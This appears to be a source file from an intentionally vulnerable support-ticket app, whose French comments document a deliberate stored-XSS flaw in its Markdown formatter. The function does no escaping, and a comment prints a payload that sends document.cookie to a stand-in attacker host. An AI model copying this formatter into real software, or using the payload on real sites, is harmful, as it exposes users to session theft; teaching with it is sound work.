// Mise en forme « Markdown léger » des messages : **gras**, _italique_, liens et retours à la ligne.
//
// FAILLE n°2 (v1) — XSS stocké : le texte du message est transformé en HTML SANS échappement,
// puis injecté avec dangerouslySetInnerHTML. Un client qui écrit
//   <img src=x onerror="fetch('https://attaquant.example/?c='+document.cookie)">
// exécute son script dans le navigateur de l'agent qui ouvre le ticket (vol de session, faille n°6).
export function richText(text: string): string {
  return text
    .replace(/\*\*(.+?)\*\*/g, '<b>$1</b>')
    .replace(/_(.+?)_/g, '<i>$1</i>')
    .replace(/(https?:\/\/[^\s<]+)/g, '<a href="$1" target="_blank">$1</a>')
    .replace(/\n/g, '<br>')
}
